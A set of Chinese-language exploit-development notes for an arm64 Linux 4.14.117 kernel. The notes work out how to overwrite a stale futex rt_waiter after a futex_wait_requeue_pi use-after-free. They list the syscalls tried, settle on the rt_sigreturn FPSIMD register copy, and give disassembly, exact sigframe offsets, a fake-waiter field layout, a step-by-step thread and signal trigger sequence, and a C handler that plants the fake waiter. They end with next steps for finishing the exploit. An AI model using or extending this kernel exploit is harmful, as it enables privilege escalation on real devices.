# 栈占位原语分析（trinket / 4.14.117）

目标：找到一个 syscall，能把用户可控数据写到 `S0−0x190 .. S0−0x140`
（S0 = syscall 入口时的内核栈指针；这里正是 `do_futex` 里 stale `rt_waiter` 的位置）。

## 几何约束

缓冲区相对入口的起点 `X`（地址 = S0−X），长度 `L`，要覆盖 waiter：

```
waiter  offsets [0x140, 0x190]      (地址 S0−0x190 .. S0−0x140)
buffer  offsets [X−L, X]
=>  X ≥ 0x190  且  X−L ≤ 0x140
```

## 候选扫描结果（全部实测反汇编）

| syscall / 函数 | X | L | 覆盖 waiter | 结论 |
|---|---|---|---|---|
| `pselect6` → `core_sys_select` `stack_fds` | 0x210 | 0x78 | 否（差 8 字节），且 res_* 被内核清零 | ✗ |
| `writev` → `vfs_writev` iovstack | 0x118 | 0x80 | 否（太浅，整个在 waiter 上方） | ✗ |
| `vmsplice` iovstack | 0x170 | 0x80 | 只覆盖 waiter+0x20..+0x50（缺 tree_entry） | ✗ |
| `process_vm_readv` iovstack | 0x158 | 0x80 | 否 | ✗ |
| `sendmsg` control msg | 0x190 | ≤0x24 | 长度不够（>0x24 走 heap） | ✗ |
| `adjtimex` / `clock_adjtime` timex | 0x118 | 0xd0 | 否（太浅） | ✗ |
| `quotactl` if_dqblk | 0x1c0 | 0x48 | 只覆盖 tree_entry（waiter+0x00..0x18） | ✗ |
| `prctl` | 0x1d0 | ≤0x58 | 否（只擦到 8 字节） | ✗ |
| `ioctl` → `ip_rt_ioctl` rtentry | ≈0x288 | 0x78 | 否（太深） | ✗ |
| `poll`/`ppoll` stack_pps | ≈0x460 | 0x100 | 否（太深） | ✗ |
| `fb_ioctl` var_screeninfo | ≈0x288 | 0xa0 | 否（太深） | ✗ |
| **`rt_sigreturn` fpsimd.vregs** | **0x290** | **0x200** | **是：waiter 在 vregs+0x100** | **✓ 候选** |

## `rt_sigreturn` 为什么可行

`sys_rt_sigreturn`（0xffffff800808ae30）反汇编：

```
stp x28, x27, [sp, #-0x60]!
...
sub sp, sp, #0x240          -> 总帧 0x2a0
...
mov  w2, #0x200             ; sizeof(fpsimd.vregs) = 32 * 16
add  x0, sp, #0x10          ; 栈上 struct fpsimd_state fpsimd
bl   __arch_copy_from_user
```

- 目的地址 = `S0−0x2a0+0x10 = S0−0x290`，长度 0x200
- waiter（S0−0x190）正好落在 `vregs + 0x100`
- 源数据是用户 sigframe 里的 FPSIMD 记录（`struct fpsimd_context.vregs`），**32×16 字节全部由用户控制**

对应源码 `arch/arm64/kernel/signal.c: restore_fpsimd_context()`：

```c
struct fpsimd_state fpsimd;
__get_user_error(magic, &ctx->head.magic);
__get_user_error(size,  &ctx->head.size);
if (magic != FPSIMD_MAGIC || size != sizeof(struct fpsimd_context))
	return -EINVAL;
err = __copy_from_user(fpsimd.vregs, ctx->vregs, sizeof(fpsimd.vregs));
```

- `FPSIMD_MAGIC = 0x46508001`，`sizeof(struct fpsimd_context) = 0x210`
- 校验通过后，0x200 字节 vregs 被原样拷到内核栈

### 映射到 fake waiter

vregs 偏移 0x100 = 第 16 个 vreg。把 fake waiter 的 0x50 字节放进 `vregs[16..20]`：

| waiter 字段 | vregs 内偏移 | 对应 vreg |
|---|---|---|
| tree_entry (0x00) | 0x100 | vreg[16], vreg[17] 前 8 字节 |
| pi_tree (0x18) | 0x118 | vreg[17] 后半 + vreg[18] |
| task (0x30) | 0x130 | vreg[19] 前半 |
| lock (0x38) | 0x138 | vreg[19] 后半 |
| prio (0x40) | 0x140 | vreg[20] 前半 |
| deadline (0x48) | 0x148 | vreg[20] 后半 |

### 触发方式

1. T2 安装 `SIGUSR1` handler（handler 里能拿到 `ucontext_t *`）
2. T2 跑完 `futex_wait_requeue_pi`（UAF 已建立）
3. T2 调 `tgkill(getpid(), gettid(), SIGUSR1)`（小帧，不会碰 0x190）
4. 返回用户态时内核投递信号 → handler 运行
5. handler 修改 sigframe 里 FPSIMD 记录的 `vregs[16..20]`，填入 fake waiter
6. handler 返回 → `rt_sigreturn` → 0x200 字节拷到 S0−0x290，**覆盖 stale waiter**
7. T2 之后不再发起 syscall（用用户态共享变量自旋）
8. T3 触发 PI chain 读 `T2->pi_blocked_on` → 使用我们伪造的 waiter

### 风险

- sigframe 其它记录必须合法（否则 parse 失败，可能在拷贝前返回）
- 信号投递路径（`setup_rt_frame`）本身会用内核栈，但它发生在 stamp **之前**，会被 sigreturn 覆盖
- T2 在 stamp 后任何 syscall 都会重新使用内核栈并破坏 stamp → 必须用纯用户态同步
- 需要把原 pselect 路线的线程时序改成 “stamp 后由另一个线程触发 chain”

## 结论

- OPPO 的 pselect 路线在本内核上不可行（差 8 字节，且 res_* 被清零）
- **`rt_sigreturn` 的 FPSIMD 拷贝是唯一在几何上完全覆盖 stale waiter 的用户可控写**
- 下一步：按上面的时序改 stamping 实现，并验证 sigframe 记录布局与 handler 写入偏移

---

## 布局验证（静态，已完成）

用内核镜像反汇编 + 4.14.117 `signal.c` 交叉验证，得出从 handler 拿到的
`ucontext_t *uc` 到 FPSIMD vregs 的精确偏移。

### 反汇编锚点（sys_rt_sigreturn @ 0xffffff800808ae30）

```
ldr  x22, [x0, #0xf8]      ; regs->sp = 用户 sigframe 指针 sf
add  x9,  x22, #0xa8       ; &sf->uc.uc_sigmask（内核只拷 8 字节）
add  x9,  x22, #0x230      ; &sf->uc.uc_mcontext.sp
add  x9,  x22, #0x238      ; &...pc
add  x9,  x22, #0x240      ; &...pstate
add  x17, x22, #0x250      ; &sf->uc.uc_mcontext.__reserved  ← 记录解析起点
```

`sf` 是 signal frame 基址，`uc = sf + 0x80`（`struct siginfo` 占 0x80）。

### 关键偏移（相对 `uc`）

| 项 | 偏移 | 说明 |
|---|---|---|
| `uc_flags` / `uc_link` | 0x00 / 0x08 | |
| `uc_stack` | 0x10 | stack_t，24 字节 |
| `uc_sigmask` | 0x28 | 用户 ABI 里是 128 字节（内核只拷 8） |
| `uc_mcontext` | 0xb0 | 16 字节对齐（sigcontext 含 aligned(16) 的 __reserved） |
| `__reserved` | 0x1d0 | = `sf+0x250`，记录链起点，16 对齐 |
| **fpsimd head.magic** | **0x1d0** | 必须是 `0x46508001` |
| **fpsimd head.size** | **0x1d4** | 必须是 `0x210` |
| `fpsr` / `fpcr` | 0x1d8 / 0x1dc | |
| **`vregs[0]`** | **0x1e0** | 32 × 16 字节，用户可控 |
| **`vregs[16]`（fake waiter 起点）** | **0x2e0** | 0x200 字节里的第 0x100 字节 |

### 与内核拷贝目的地址的对应

- `sys_rt_sigreturn` 帧 0x2a0，`fpsimd.vregs` 目的地址 = `S0−0x290`
- stale waiter = `S0−0x190`
- ⇒ waiter 在 vregs 里偏移 **0x100**，正好是 `uc+0x2e0`

### handler 写法（布局自检）

```c
static void stamp_handler(int sig, siginfo_t *si, void *ucp) {
    unsigned char *uc = (unsigned char *)ucp;
    uint32_t magic = *(uint32_t *)(uc + 0x1d0);
    uint32_t size  = *(uint32_t *)(uc + 0x1d4);
    if (magic != 0x46508001u || size != 0x210u) {
        /* 布局不符，放弃本次 stamp */
        return;
    }
    memcpy(uc + 0x2e0, fake_waiter, 0x50);
}
```

- 注册时必须带 `SA_SIGINFO`，handler 第三参数才是 `ucontext_t *`
- 只改 `vregs[16..20]`（0x2e0..0x330），不动 head，magic/size 保持合法
- 返回后内核自动执行 `rt_sigreturn`，在 `restore_fpsimd_context()` 里把 0x200 字节拷到内核栈

### 已确认的常量

| 常量 | 值 | 来源 |
|---|---|---|
| `FPSIMD_MAGIC` | `0x46508001` | `arch/arm64/include/uapi/asm/sigcontext.h` |
| `sizeof(struct fpsimd_context)` | `0x210` | 同上；内核 `cmp x8,#0x210` 验证 |
| `vregs` 大小 | `0x200` | `mov w2,#0x200` |
| `SIGFRAME_MAXSZ` 检查 | `sf+0x10000` | `add x10,x22,#0x10,lsl#12` |

## 下一步

1. 编译一个**纯布局自检**程序（SA_SIGINFO handler 打印 `uc+0x1d0` 的 magic/size），
   在设备上跑一次即可确认真机布局 —— 这是零风险步骤
2. 布局确认后，把 P2b 的 stamping 换成信号方案，并按新时序改线程同步
